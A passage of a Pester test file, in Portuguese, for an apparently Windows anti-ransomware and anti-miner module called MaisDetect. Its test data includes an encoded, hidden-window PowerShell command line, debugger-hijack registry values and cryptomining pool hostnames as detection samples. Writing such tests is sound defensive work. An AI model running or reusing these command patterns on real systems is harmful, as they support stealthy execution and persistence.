            $script:as = 'Valida'; Test-MDHideoutItem (& $i 'AppInit' "$($script:t)/x.dll") | Should -Be ''
            Test-MDHideoutItem (& $i 'Depurador' 'C:\Windows\System32\cmd.exe') | Should -Match 'abre o cmd'
            Test-MDHideoutItem (& $i 'Depurador' 'C:\Windows\System32\systray.exe' 'MsMpEng.exe') | Should -Match 'impede'
            Test-MDHideoutItem (& $i 'Depurador' 'C:\T\procexp64.exe' 'taskmgr.exe') | Should -Be ''
            Test-MDHideoutItem (& $i 'Depurador' 'C:\VS\vsjitdebugger.exe') | Should -Be ''
        }
    }
    It '99: o que já existia vira referência; o novo dispara e, em Observar, não retira' {
        InModuleScope MaisDetect.Protect {
            $pol = Import-MDPolicy; $e = New-MDRuleState; Mock Remove-MDHideoutItem { [pscustomobject]@{ Id = 'z' } }; Mock Get-MDQuickSignature { 'Invalida' }
            [IO.File]::WriteAllText("$($script:t)/x.dll", 'x'); $script:vals = @('velha')
            Mock Get-MDHideoutItem { foreach ($v in $script:vals) { [pscustomobject]@{ Tipo = 'Pacote de senha'; Local = 'k'; Nome = 'n'; Valor = $v; Arquivos = @("$($script:t)/x.dll"); Quem = 'q' } } }
            Invoke-MDHideoutMinute -Policy $pol -Estado $e; Should -Invoke Write-MDAlert -Times 0 -Exactly
            $script:vals = @('velha', 'nova'); $e.ProxEsconde = $null
            Invoke-MDHideoutMinute -Policy $pol -Estado $e
            Should -Invoke Write-MDAlert -Times 1 -Exactly -ParameterFilter { $Regra -eq 99 -and $Acao -eq 'Só observou' }; Should -Invoke Remove-MDHideoutItem -Times 0 -Exactly
            Mock Get-MDRuleStage { 'Ativado' }; $e.ProxEsconde = $null; $e.Avisos = @{}
            Invoke-MDHideoutMinute -Policy $pol -Estado $e; Should -Invoke Remove-MDHideoutItem -Times 1 -Exactly -ParameterFilter { $Item.Valor -eq 'nova' }
        }
    }
}

Describe 'Banco mexido e minerador escondido (83, 90 e 91)' {
    BeforeEach {
        $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid()); [void][IO.Directory]::CreateDirectory($env:MAISDETECT_HOME)
        InModuleScope MaisDetect.Protect { Mock Write-MDAlert { }; Mock Suspend-MDProcess { [pscustomobject]@{ Id = 'p' } }; Mock Test-MDOwnEngine { $false }; Mock Get-MDFileIdentity { 'sha:1' } }
    }
    It '83: aprende por 7 dias, ignora o banco e o backup, e não aprende programa sem assinatura em pasta de usuário' {
        InModuleScope MaisDetect.Protect {
            Mock Get-MDRuleStage { 'Ativado' }; $pol = Import-MDPolicy; $e = New-MDRuleState
            $script:quem = @(); Mock Get-MDFileHolder { $script:quem }; Mock Get-MDQuickSignature { if ($Caminho -match 'bom') { 'Valida' } else { 'Invalida' } }
            $ev = { param($c, $a = '') $e['Banco'] = $null; $t = 'Changed'; if ($a) { $t = 'Renamed' }; Add-MDDatabaseEvent -Evento $t, $c, $a, '1' -Estado $e; $e.Avisos = @{}; Step-MDDatabaseFile -Policy $pol -Estado $e }
            $p = { param($n, $c) [pscustomobject]@{ Pid = 77; Nome = $n; Caminho = $c } }
            $script:quem = @(& $p 'oracle' 'C:\oracle\bin\oracle.exe'); & $ev 'D:\oradata\users01.dbf' | Should -Be ''
            $script:quem = @(& $p 'rotina' 'C:\Sistema\rotina.exe'); & $ev 'D:\oradata\users01.dbf' | Should -Be ''   # aprendendo
            $script:quem = @(& $p 'x' 'C:\Users\Public\x.exe'); & $ev 'D:\oradata\users01.dbf' | Should -Be 'Pausou o programa'
            $script:quem = @(& $p 'oracle' 'C:\Users\Public\oracle.exe'); & $ev 'D:\oradata\users01.dbf' | Should -Be 'Pausou o programa'
            $b = Read-MDBase 'banco-uso'; foreach ($k in @($b.Keys)) { if ($k -like '#inicio*') { $b.Remove($k) } }; $b["#inicio|$((Get-Date).AddDays(-8).ToString('yyyy-MM-dd'))"] = $true; Save-MDBase 'banco-uso' $b
            $script:quem = @(& $p 'rotina' 'C:\Sistema\rotina.exe'); & $ev 'D:\oradata\users01.dbf' | Should -Be ''
            $script:quem = @(& $p 'bom' 'C:\App\bom.exe'); & $ev 'D:\sql\base.mdf' | Should -Be 'Avisou'
            $script:quem = @(& $p 'novo' 'C:\App\novo.exe'); & $ev 'D:\sql\base.mdf' | Should -Be 'Pausou o programa'
            $script:quem = @(); & $ev 'D:\sql\base.mdf.a8k3' 'D:\sql\base.mdf' | Should -Be 'Avisou'
            & $ev 'D:\sql\base.bak.zip' 'D:\sql\base.bak' | Should -Be ''
        }
    }
    It '90: pausa o comando escondido, avisa o aberto, e exige CPU e conexão' {
        InModuleScope MaisDetect.Protect {
            $pol = Import-MDPolicy; $e = New-MDRuleState
            $m = @{ Cpu = @{}; Externas = @{ 10 = 1; 11 = 1; 13 = 1 }; Tabela = @(
                    [pscustomobject]@{ ProcessId = 10; Name = 'powershell.exe'; ExecutablePath = 'C:\W\powershell.exe'; CommandLine = "powershell -nop -w hidden -enc $('QQBB' * 20)" }
                    [pscustomobject]@{ ProcessId = 11; Name = 'powershell.exe'; ExecutablePath = 'C:\W\powershell.exe'; CommandLine = 'powershell -File D:\Rotinas\envio.ps1' }
                    [pscustomobject]@{ ProcessId = 12; Name = 'powershell.exe'; ExecutablePath = 'C:\W\powershell.exe'; CommandLine = 'powershell -File D:\Rotinas\calculo.ps1' }
                    [pscustomobject]@{ ProcessId = 13; Name = 'powershell.exe'; ExecutablePath = 'C:\W\powershell.exe'; CommandLine = 'powershell -File D:\Rotinas\leve.ps1' }) }
            foreach ($i in 10, 11, 12) { $m.Cpu[$i] = @{ Pct = 40.0 } }; $m.Cpu[13] = @{ Pct = 0.5 / [Environment]::ProcessorCount }
            foreach ($i in 1..9) { Invoke-MDHostMiner -Mineracao $m -Policy $pol -Estado $e | Should -Be '' }
            [void](Invoke-MDHostMiner -Mineracao $m -Policy $pol -Estado $e); [void](Invoke-MDHostMiner -Mineracao $m -Policy $pol -Estado $e)
            Should -Invoke Suspend-MDProcess -Times 1 -Exactly -ParameterFilter { $ProcessId -eq 10 }
            Should -Invoke Write-MDAlert -Times 1 -Exactly -ParameterFilter { $Acao -eq 'Avisou' -and $Regra -eq 90 -and $Mensagem -match 'envio' }
            Should -Invoke Write-MDAlert -Times 2 -Exactly
            Get-MDHiddenCommand 'powershell -WindowStyle Hidden -File D:\Rotinas\a.ps1' | Should -Be ''; Get-MDHiddenCommand 'powershell -w hidden -c calc' | Should -Not -Be ''
        }
    }
    It '91: some duas vezes e volta: confirma; programa que só oscila uma vez não' {
        InModuleScope MaisDetect.Protect {
            $pol = Import-MDPolicy; $e = New-MDRuleState
            $m = @{ Ultima = (Get-Date); Conteudo = @{}; Cpu = @{ 20 = @{ Pct = 50.0; Medios = 5 }; 21 = @{ Pct = 60.0; Medios = 5 } }; Tabela = @([pscustomobject]@{ ProcessId = 20; Name = 'wf.exe'; ExecutablePath = 'C:\ProgramData\wf.exe' }, [pscustomobject]@{ ProcessId = 21; Name = 'firme.exe'; ExecutablePath = 'C:\App\firme.exe' }) }
            $e['Mineracao'] = $m; $script:cpu = @{ 20 = 100.0; 21 = 100.0 }; Mock Get-MDCpuSeconds { $script:cpu[$ProcessId] }
            Mock Get-MDFileMark { @{ Marcas = 'a, b, c'; Quantas = 3; Assinatura = 'Invalida' } }; Mock Move-MDThreatWithCopy { [pscustomobject]@{ Id = 'q' } }
            $tm = [pscustomobject]@{ Nome = 'Taskmgr.exe' }
            foreach ($v in 1, 2) {
                Start-MDWatchTrap -Processo $tm -Estado $e -Policy $pol; $q = $e.Olhar.Quando
                Step-MDWatchTrap -Estado $e -Agora $q.AddSeconds(1); $e.Olhar.Itens[0].Em | Should -BeNullOrEmpty
                Step-MDWatchTrap -Estado $e -Agora $q.AddSeconds(4); $script:cpu[21] += 10 * [Environment]::ProcessorCount * 0.6
                Step-MDWatchTrap -Estado $e -Agora $q.AddSeconds(15); $e.Olhar | Should -BeNullOrEmpty
                $r = Invoke-MDWatchTrapMinute -Mineracao $m -Policy $pol -Estado $e
                if ($v -eq 1) { $r | Should -Be ''; $e.Some.Count | Should -Be 1 } else { $r | Should -Be 'Retirou' }
            }
            Should -Invoke Move-MDThreatWithCopy -Times 1 -Exactly -ParameterFilter { $Caminho -eq 'C:\ProgramData\wf.exe' }
        }
    }
}

Describe 'Modo reforçado e pontuação de sinais (108)' {
    BeforeEach {
        $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid().ToString('N'))
        Mock Write-MDAlert { } -ModuleName MaisDetect.Protect
        Mock Suspend-MDProcess { [pscustomobject]@{ Id = 'a1' } } -ModuleName MaisDetect.Protect
        Mock Get-MDPersistItem { } -ModuleName MaisDetect.Protect
        Mock Get-MDFileMark { @{ Marcas = ''; Quantas = 0; Assinatura = '' } } -ModuleName MaisDetect.Protect
        Mock Get-MDQuickSignature { 'Invalida' } -ModuleName MaisDetect.Protect
    }
    AfterAll { $env:MAISDETECT_HOME = $null }
    It 'Observar age como Ativada enquanto está ligado; Desligado continua desligado e a 22 fica de fora' {
        InModuleScope MaisDetect.Protect {
            $pol = Import-MDPolicy; foreach ($x in @(@(83, 'Observar'), @(22, 'Observar'), @(81, 'Desligado'))) { $pol.Regras.Estagios | Add-Member -NotePropertyName "$($x[0])" -NotePropertyValue $x[1] -Force }
            Get-MDRuleStage -Id 83 -Policy $pol | Should -Be 'Observar'
            Set-MDReinforced -Ligar -Horas 2 -Usuario 'eu'
            Get-MDRuleStage -Id 83 -Policy $pol | Should -Be 'Ativado'; Get-MDRuleBaseStage -Id 83 -Policy $pol | Should -Be 'Observar'
            Get-MDRuleStage -Id 22 -Policy $pol | Should -Be 'Observar'; Get-MDRuleStage -Id 81 -Policy $pol | Should -Be 'Desligado'
            Test-MDRuleLowering -Estagios @{ 83 = 'Observar' } -Policy $pol | Should -BeFalse
            $r = @(Get-MDRule -Policy $pol -SemContagem | Where-Object { $_.Id -eq 83 })[0]; $r.Estagio | Should -Be 'Observar'; $r.Nota | Should -Match 'Modo reforçado ligado'
            $g = Get-MDReinforced; $g.Ligado | Should -BeTrue; $g.Quem | Should -Be 'eu'; ([datetime]$g.Ate - (Get-Date)).TotalMinutes | Should -BeGreaterThan 115
            Set-MDReinforced -Usuario 'eu'
            Get-MDRuleStage -Id 83 -Policy $pol | Should -Be 'Observar'; (Get-MDReinforced).Ligado | Should -BeFalse
            Start-MDReinforcedAuto -Motivo 'x'; (Get-MDReinforced).Ligado | Should -BeFalse
        }
    }
    It 'liga sozinho quando uma infecção foi retirada, não encurta o que já valia, e avisa quando termina' {
        InModuleScope MaisDetect.Protect {
            $pol = Import-MDPolicy; $e = New-MDRuleState
            [void](Invoke-MDRuleHit -Regra 81 -Policy $pol -Estado $e -Texto 'teste' -Chave 'a'); (Get-MDReinforced).Ligado | Should -BeFalse
            [void](Invoke-MDRuleHit -Regra 81 -Policy $pol -Estado $e -Texto 'teste' -Chave 'b' -Fazer { $true } -Rotulo 'Desligou')
            $g = Get-MDReinforced; $g.Ligado | Should -BeTrue; $g.Sozinho | Should -BeTrue; $g.Motivo | Should -Match '81'
            Set-MDReinforced -Ligar -Horas 1; ([datetime](Get-MDReinforced).Ate - (Get-Date)).TotalHours | Should -BeGreaterThan 23
            $d = Read-MDReinforced; $d.Ate = (Get-Date).ToUniversalTime().AddMinutes(-1).Ticks; Save-MDReinforced $d
            Mock Write-MDRegistro { }; Invoke-MDReinforcedMinute; Invoke-MDReinforcedMinute
            Should -Invoke Write-MDRegistro -Times 1 -Exactly -ParameterFilter { $Mensagem -match 'terminou' }
        }
    }
    It '108: soma cada sinal uma vez, esquece depois de 24 horas' {
        InModuleScope MaisDetect.Protect {
            $e = New-MDRuleState
            foreach ($i in 1..3) { Add-MDSignal -Estado $e -Chave 'C:\X\a.exe' -Tipo 'rede' -Peso 1 -Texto 'r' }
            Add-MDSignal -Estado $e -Chave 'c:\x\A.exe' -Tipo 'pai' -Peso 2 -Texto 'p'
            $e.Sinais.Count | Should -Be 1; $p = Get-MDSignalScore $e.Sinais['c:\x\a.exe']; $p.Pontos | Should -Be 3; $p.Forte | Should -BeTrue
            $e.Sinais['c:\x\a.exe'].Itens['pai'].Em = (Get-Date).AddHours(-25); (Get-MDSignalScore $e.Sinais['c:\x\a.exe']).Pontos | Should -Be 1
        }
    }
    It '108: nos primeiros 7 dias só registra; depois pausa o programa novo e só avisa o que já conhecia' {
        $d = Join-Path $TestDrive 'temp'; [void](New-Item -ItemType Directory $d -Force)
        InModuleScope MaisDetect.Protect -Parameters @{ d = $d } {
            $pol = Import-MDPolicy; $e = New-MDRuleState
            foreach ($n in 'velho.exe', 'novo.exe', 'assinado.exe') { [IO.File]::WriteAllText("$d/$n", 'x') }
            Mock Get-MDQuickSignature { if ($Caminho -like '*assinado*') { 'Valida' } else { 'Invalida' } }
            Mock Test-MDUserWritablePath { $true }
            Mock Get-MDPersistItem { foreach ($n in 'velho.exe', 'novo.exe', 'assinado.exe') { [pscustomobject]@{ Comando = "`"$d/$n`" -k"; Desligado = $false } } }
            $m = @{ Cpu = @{}; Externas = @{}; Conteudo = @{}; Tabela = @() }
            $por = { param($i, $n) $m.Tabela += [pscustomobject]@{ ProcessId = $i; Name = $n; ExecutablePath = "$d/$n"; CommandLine = "$d/$n" }; $m.Cpu[$i] = @{ Medios = 6; Pct = 40.0 }; $m.Externas[$i] = 1 }
            . $por 1000010 'velho.exe'; . $por 1000012 'assinado.exe'
            Invoke-MDSignalMinute -Mineracao $m -Policy $pol -Estado $e | Should -Be ''
            Should -Invoke Write-MDAlert -Times 0 -Exactly
            Get-MDSignalNote | Should -Match 'por mais 7 dias.*velho.exe com 7'
            $b = Read-MDBase 'sinais'; $b.Count | Should -Be 2
            foreach ($k in @($b.Keys)) { if ($k -like '#inicio*') { $b.Remove($k) } }; $b["#inicio|$((Get-Date).AddDays(-8).ToString('yyyy-MM-dd'))"] = $true; Save-MDBase 'sinais' $b
            . $por 1000011 'novo.exe'
            [void](Invoke-MDSignalMinute -Mineracao $m -Policy $pol -Estado $e); [void](Invoke-MDSignalMinute -Mineracao $m -Policy $pol -Estado $e)
            Should -Invoke Suspend-MDProcess -Times 1 -Exactly -ParameterFilter { $ProcessId -eq 1000011 }
            Should -Invoke Write-MDAlert -Times 1 -Exactly -ParameterFilter { $Regra -eq 108 -and $Acao -eq 'Pausou o programa' -and $Mensagem -match 'liga sozinho' }
            Should -Invoke Write-MDAlert -Times 1 -Exactly -ParameterFilter { $Regra -eq 108 -and $Acao -eq 'Avisou' -and $Mensagem -match 'velho.exe' }
            Should -Invoke Write-MDAlert -Times 2 -Exactly
        }
    }
    It '108: interpretador só soma quando abriu de um jeito estranho' {
        InModuleScope MaisDetect.Protect {
            $pol = Import-MDPolicy; $e = New-MDRuleState
            $l = "powershell -nop -w hidden -enc $('QQBB' * 20)"
            Add-MDProcessSignal -Processo ([pscustomobject]@{ Pid = 1000020; Nome = 'powershell.exe'; Caminho = 'C:\W\powershell.exe'; Pai = 'explorer.exe'; Linha = 'powershell -File D:\Rotinas\a.ps1' }) -Estado $e -Policy $pol
            $e['Sinais'] | Should -BeNullOrEmpty
            Add-MDProcessSignal -Processo ([pscustomobject]@{ Pid = 1000021; Nome = 'powershell.exe'; Caminho = 'C:\W\powershell.exe'; Pai = 'C:\W\w3wp.exe'; Linha = $l }) -Estado $e -Policy $pol
            (Get-MDSignalScore $e.Sinais['pid:1000021']).Pontos | Should -Be 4
            $m = @{ Cpu = @{ 1000020 = @{ Medios = 9 }; 1000021 = @{ Medios = 9 } }; Externas = @{ 1000020 = 1; 1000021 = 1 }; Conteudo = @{}; Tabela = @(
                    [pscustomobject]@{ ProcessId = 1000020; Name = 'powershell.exe'; ExecutablePath = 'C:\W\powershell.exe'; CommandLine = 'powershell -File D:\Rotinas\a.ps1' }
                    [pscustomobject]@{ ProcessId = 1000021; Name = 'powershell.exe'; ExecutablePath = 'C:\W\powershell.exe'; CommandLine = $l }) }
            $b = @{ "#inicio|$((Get-Date).AddDays(-8).ToString('yyyy-MM-dd'))" = $true }; Save-MDBase 'sinais' $b
            Invoke-MDSignalMinute -Mineracao $m -Policy $pol -Estado $e | Should -Be 'Pausou o programa'
            Should -Invoke Suspend-MDProcess -Times 1 -Exactly
            # Fechou e o número foi reaproveitado por outro comando: recomeça do zero
            $m.Tabela[1].CommandLine = 'powershell -File D:\Rotinas\b.ps1'; [void](Invoke-MDSignalMinute -Mineracao $m -Policy $pol -Estado $e); $e.Sinais.Count | Should -Be 0
        }
    }
}

Describe 'Recursos novos (109 a 113)' {
    BeforeEach {
        $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid().ToString('N'))
        Mock Write-MDAlert { } -ModuleName MaisDetect.Protect
        Mock Write-MDRegistro { } -ModuleName MaisDetect.Protect
    }
    AfterAll { $env:MAISDETECT_HOME = $null }
    It '109: cria escondidas, repõe a apagada só avisando, e responde quando o conteúdo muda ou o nome ganha uma extensão' {
        $d = Join-Path $TestDrive 'discoA'; $d2 = Join-Path $TestDrive 'discoB'; foreach ($x in $d, $d2) { [void](New-Item -ItemType Directory $x -Force) }
        InModuleScope MaisDetect.Protect -Parameters @{ d = $d; d2 = $d2 } {
            $pol = Import-MDPolicy; $e = New-MDRuleState
            Mock Get-MDExtraCanaryFolder { $d, $d2 }; Mock Invoke-MDRansomwareResponse { }
            Invoke-MDExtraCanary -Policy $pol -Estado $e | Should -Be ''
            (Get-MDExtraCanary).Count | Should -Be 4; (Get-MDResourceNote)[109] | Should -Match '4 arquivos-isca em 2'
            $a = Join-Path $d '!maisdetect-nao-apagar.docx'; $z = Join-Path $d2 'zzz-maisdetect-nao-apagar.xlsx'
            Remove-Item -LiteralPath $a -Force
            Invoke-MDExtraCanary -Policy $pol -Estado $e | Should -Be 'Avisou'
            [IO.File]::Exists($a) | Should -BeTrue; Should -Invoke Invoke-MDRansomwareResponse -Times 0 -Exactly
            Invoke-MDExtraCanary -Policy $pol -Estado $e | Should -Be ''
            [IO.File]::Move($z, "$z.lockbit")
            Invoke-MDExtraCanary -Policy $pol -Estado $e | Should -Be 'respondeu'
            Should -Invoke Invoke-MDRansomwareResponse -Times 1 -Exactly -ParameterFilter { $Regra -eq 109 -and $Motivo -match 'zzz-' }
            $e.Avisos.Clear(); [IO.File]::WriteAllText($a, 'cifrado')
            Invoke-MDExtraCanary -Policy $pol -Estado $e | Should -Be 'respondeu'
            Should -Invoke Invoke-MDRansomwareResponse -Times 2 -Exactly
            Invoke-MDExtraCanary -Policy $pol -Estado $e -Remover | Out-Null
            (Get-MDExtraCanary).Count | Should -Be 0
            [IO.File]::Exists((Join-Path $d 'zzz-maisdetect-nao-apagar.xlsx')) | Should -BeFalse; [IO.File]::ReadAllText($a) | Should -Be 'cifrado'
        }
    }
    It '109: a vigia de arquivos ignora a criação da isca e age na troca de nome' {
        InModuleScope MaisDetect.Protect {
            $pol = Import-MDPolicy; $e = New-MDRuleState; $c = 'D:\!maisdetect-nao-apagar.docx'
            Save-MDExtraCanary @{ $c.ToLower() = @{ Caminho = $c; Hash = 'x' } }
            Mock Test-MDExtraCanary { $script:rIsca }; Mock Invoke-MDRansomwareResponse { }; Mock Get-MDExtraCanaryFolder { }
            $script:rIsca = ''
            Add-MDExtraCanaryEvent -Evento @('Created', $c, '', '0') -Estado $e -Policy $pol | Should -BeTrue
            Add-MDExtraCanaryEvent -Evento @('Changed', $c, '', '0') -Estado $e -Policy $pol | Should -BeTrue
            Add-MDExtraCanaryEvent -Evento @('Changed', 'D:\a.docx', '', '0') -Estado $e -Policy $pol | Should -BeFalse
            Should -Invoke Invoke-MDRansomwareResponse -Times 0 -Exactly
            $script:rIsca = 'Sumiu'
            Add-MDExtraCanaryEvent -Evento @('Renamed', 'D:\Xk2f.9aBz', $c, '0') -Estado $e -Policy $pol | Should -BeTrue
            Should -Invoke Invoke-MDRansomwareResponse -Times 1 -Exactly
        }
    }
    It '110: põe na fila só programa recente das pastas comuns; família certa vai à quarentena com o número 110, Winthor só avisa' {
        $d = Join-Path $TestDrive 'comuns'; [void](New-Item -ItemType Directory "$d/sub" -Force)
        InModuleScope MaisDetect.Protect -Parameters @{ d = $d } {
            $pol = Import-MDPolicy; $e = New-MDRuleState
            foreach ($n in 'a.exe', 'sub/b.dll', 'c.txt', 'velho.exe') { [IO.File]::WriteAllBytes("$d/$n", (New-Object byte[] 2048)) }
            $f = @{ Fila = (New-Object System.Collections.Generic.Queue[string]); Vistos = @{} }; $e['Familias'] = $f
            Add-MDNewProgram -F $f -Raiz $d; $f.Fila.Count | Should -Be 3
            Add-MDNewProgram -F $f -Raiz $d; $f.Fila.Count | Should -Be 3
            [IO.File]::WriteAllBytes("$d/novo.exe", (New-Object byte[] 4096))
            Add-MDOpenedProgram -Caminho "$d/novo.exe" -Estado $e -Policy $pol; Add-MDOpenedProgram -Caminho "$d/novo.exe" -Estado $e -Policy $pol; $f.Fila.Count | Should -Be 4
            Mock Get-MDWebRoot { "$d/sub".Replace('/', '\') }; Mock Get-MDWebTempRoot { }
            Get-MDFamilyRule ("$d/sub".Replace('/', '\') + '\b.dll') | Should -Be 80; Get-MDFamilyRule 'C:\X\a.exe' | Should -Be 110
            Mock Get-MDQuickSignature { 'Invalida' }; Mock Move-MDThreatWithCopy { [pscustomobject]@{ Id = 'q' } }
            [IO.File]::WriteAllText("$d/winthor.exe", 'y')
            Invoke-MDFamilyResult -Saida "Win32_Ransomware_X $d/a.exe`nWin32_Ransomware_X $d/winthor.exe" -Policy $pol -Estado $e
            Should -Invoke Move-MDThreatWithCopy -Times 1 -Exactly -ParameterFilter { $Caminho -eq "$d/a.exe" }
            Should -Invoke Write-MDAlert -Times 1 -Exactly -ParameterFilter { $Regra -eq 110 -and $Acao -eq 'Retirou' }
            Should -Invoke Write-MDAlert -Times 1 -Exactly -ParameterFilter { $Regra -eq 110 -and $Acao -eq 'Avisou' }
        }
    }
    It '111: tira a permissão só onde não há programa, conta quem ficou de fora e devolve ao desligar' {
        $d = Join-Path $TestDrive 'negar'; foreach ($x in 'docs', 'ferramentas', 'bin') { [void](New-Item -ItemType Directory "$d/$x" -Force) }; [IO.File]::WriteAllText("$d/ferramentas/x.exe", 'x')
        InModuleScope MaisDetect.Protect -Parameters @{ d = $d } {
            $pol = Import-MDPolicy; $e = New-MDRuleState; $script:chamou = @(); Mock Set-MDDenyExecute { $script:chamou += "$([bool]$Remover)|$Pasta" }
            Invoke-MDDenyFolder -Policy $pol -Estado $e -Pasta "$d/docs", "$d/ferramentas"
            $script:chamou | Should -Be @("False|$d/docs"); (Get-MDResourceNote)[111] | Should -Match 'Vale em 1 pasta.*ferramentas'
            $e['ProxNegar'] = $null; Invoke-MDDenyFolder -Policy $pol -Estado $e -Pasta "$d/docs"; $script:chamou.Count | Should -Be 1
            $pol.Regras.Estagios | Add-Member -NotePropertyName '111' -NotePropertyValue 'Desligado' -Force
            Invoke-MDDenyFolder -Policy $pol -Estado $e; $script:chamou[-1] | Should -Be "True|$d/docs"; (Read-MDBase 'travadas-mais').Count | Should -Be 0
            Test-MDTrashProgram 'D:\$Recycle.Bin\S-1-5-21-1\$RA.exe' | Should -BeTrue; Test-MDTrashProgram 'D:\x\$Recycle.Bin\a.exe' | Should -BeFalse
            @(Get-MDUploadFolder -Raiz $d).Count | Should -Be 1
        }
    }
    It '112: bloqueia os endereços, avisa quem procurou e tira tudo ao desligar' {
        InModuleScope MaisDetect.Protect {
            $pol = Import-MDPolicy; $e = New-MDRuleState; $script:nr = @{}
            function Get-DnsClientNrptRule { foreach ($k in @($script:nr.Keys)) { [pscustomobject]@{ Name = $k; Namespace = @($script:nr[$k]); Comment = 'Mais Detect: mineração' } }; [pscustomobject]@{ Name = 'dele'; Namespace = @('.empresa.local'); Comment = '' } }
            function Add-DnsClientNrptRule { param($Namespace, $NameServers, $Comment) $script:nr["r$($script:nr.Count)$Namespace"] = $Namespace; $null = $NameServers, $Comment }
            function Remove-DnsClientNrptRule { param($Name, [switch]$Force) if ($Name -eq 'dele') { throw 'não é nossa' }; $script:nr.Remove($Name); $null = $Force }
            Mock Test-MDCommand { $true }; Mock Get-MDPoolNameList { 'nanopool.org', 'c3pool.com' }
            Invoke-MDPoolNameBlock -Policy $pol -Estado $e; $script:nr.Count | Should -Be 2
            $e['ProxNomes'] = $null; Invoke-MDPoolNameBlock -Policy $pol -Estado $e; $script:nr.Count | Should -Be 2
            $ev = @('xmr-eu1.nanopool.org', 'www.empresa.com.br', 'fakenanopool.org') | ForEach-Object { [pscustomobject]@{ Properties = @([pscustomobject]@{ Value = $_ }) } }
            Read-MDPoolAttempt -Policy $pol -Estado $e -Evento $ev | Should -Be 'Avisou'
            Should -Invoke Write-MDAlert -Times 1 -Exactly -ParameterFilter { $Regra -eq 112 -and $Mensagem -match 'xmr-eu1.nanopool.org' }
            Invoke-MDPoolNameBlock -Policy $pol -Estado $e -Remover; $script:nr.Count | Should -Be 0
        }
    }
    It '113: escolhe os discos certos, limpa só as próprias e sabe quando a queda foi rotina' {
        InModuleScope MaisDetect.Protect {
            $a = Get-Date
            $v = @([pscustomobject]@{ Letra = 'C:\'; Id = 'vc'; Tamanho = 100GB; Livre = 50GB }, [pscustomobject]@{ Letra = 'D:\'; Id = 'vd'; Tamanho = 100GB; Livre = 5GB }, [pscustomobject]@{ Letra = 'E:\'; Id = 've'; Tamanho = 100GB; Livre = 40GB })
            $c = @([pscustomobject]@{ Id = 'x1'; Volume = 've'; Em = $a.AddHours(-1) }); $n = @()
            foreach ($i in 1..14) { $c += [pscustomobject]@{ Id = "n$i"; Volume = 'vc'; Em = $a.AddHours(-4 * $i - 1) }; $n += [pscustomobject]@{ Id = "n$i" } }
            $c += [pscustomobject]@{ Id = 'dele'; Volume = 'vc'; Em = $a.AddDays(-90) }
            $p = Get-MDShadowPlan -Volume $v -Copia $c -Nossas $n -Agora $a
            @($p.Criar | ForEach-Object { $_.Letra }) | Should -Be @('C:\'); $p.Cheios | Should -Be @('D:\'); @($p.Tirar | ForEach-Object { $_.Id }) | Should -Be @('n14', 'n13')
            Mock Get-WinEvent { }
            $script:MDSombraTirei = 2; Test-MDShadowDropOk 14 12 | Should -BeTrue; Test-MDShadowDropOk 14 12 | Should -BeFalse
            $script:MDSombraTirei = 5; Test-MDShadowDropOk 5 0 | Should -BeFalse
            $pol = Import-MDPolicy; $e = New-MDRuleState
            Mock Get-MDShadowInfo { @{ Volumes = $v; Copias = $c } }; Mock Start-MDShadowCopy { @{ Volume = $Volume } }; Mock Remove-MDShadowCopy { }; Save-MDShadowList $n
            Mock Complete-MDShadowCopy { @{ Codigo = 0; Id = 'novo'; Erro = '' } }
            Invoke-MDShadowMinute -Policy $pol -Estado $e
            Should -Invoke Remove-MDShadowCopy -Times 2 -Exactly; Should -Invoke Start-MDShadowCopy -Times 1 -Exactly
            Invoke-MDShadowMinute -Policy $pol -Estado $e; $e['ProxSombra'] | Should -Not -BeNullOrEmpty
            (Get-MDResourceNote)[113] | Should -Match 'menos de 15% livre: D'
        }
    }
}

Describe 'Ataque de mentira das regras novas' {
    BeforeEach { $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid().ToString('N')) }
    AfterAll { $env:MAISDETECT_HOME = $null }
    It 'cada decisão reconhece o ataque inventado, sem alerta, sem pausar e sem deixar arquivo' {
        InModuleScope MaisDetect.Protect {
            Mock Write-MDAlert { }; Mock Suspend-MDProcess { }; Mock Get-MDQuickSignature { 'Invalida' }; Mock Get-MDExeInfoVista { @{ Original = ''; Empresa = '' } }
            $s = Test-MDNewRuleSimulation
            foreach ($k in $s.Keys) { $s[$k] | Should -BeTrue -Because "regra $k" }
            $s.Count | Should -Be 18; Should -Invoke Write-MDAlert -Times 0 -Exactly; Should -Invoke Suspend-MDProcess -Times 0 -Exactly
            @(Get-ChildItem -LiteralPath ([IO.Path]::GetTempPath()) -Filter 'MaisDetect-simulacao-*').Count | Should -Be 0
        }
    }
    It 'os recursos desligados não aparecem como falha' {
        InModuleScope MaisDetect.Protect {
            Mock Get-MDTaskTree { 1, 2 }
            $pol = Import-MDPolicy; $r = @(Test-MDResourceReady -Policy $pol); @($r | Where-Object { $_.Id -eq 98 })[0].Ok | Should -BeTrue; @($r | Where-Object { $_.Id -eq 109 })[0].Ok | Should -BeFalse
            $pol.Regras.Estagios | Add-Member -NotePropertyName '109' -NotePropertyValue 'Desligado' -Force
            @(Test-MDResourceReady -Policy $pol | Where-Object { $_.Id -eq 109 })[0].Pular | Should -BeTrue
        }
    }
}

Describe 'Segunda leva: ransomware e mineração (84 a 89, 92 a 94)' {
    BeforeEach {
        $env:MAISDETECT_HOME = Join-Path $TestDrive ([guid]::NewGuid()); [void][IO.Directory]::CreateDirectory($env:MAISDETECT_HOME)
        InModuleScope MaisDetect.Protect { Mock Write-MDAlert { }; Mock Suspend-MDProcess { [pscustomobject]@{ Id = 'p' } }; Mock Get-MDRuleStage { 'Ativado' }; Mock Get-MDFileIdentity { 'sha:1' }; Mock Test-MDWinthorFile { $false }; Mock Get-MDQuickSignature { if ($Caminho -match 'bom') { 'Valida' } else { 'Invalida' } } }
    }
    It '84: pausa quem lê e grava igual por dois minutos com muitas pastas mudando; cópia, assinado e Winthor não' {
        InModuleScope MaisDetect.Protect {
            $pol = Import-MDPolicy; $e = New-MDRuleState; $script:v = 0
            Mock Get-CimInstance { $script:v++; $n = 200MB * $script:v
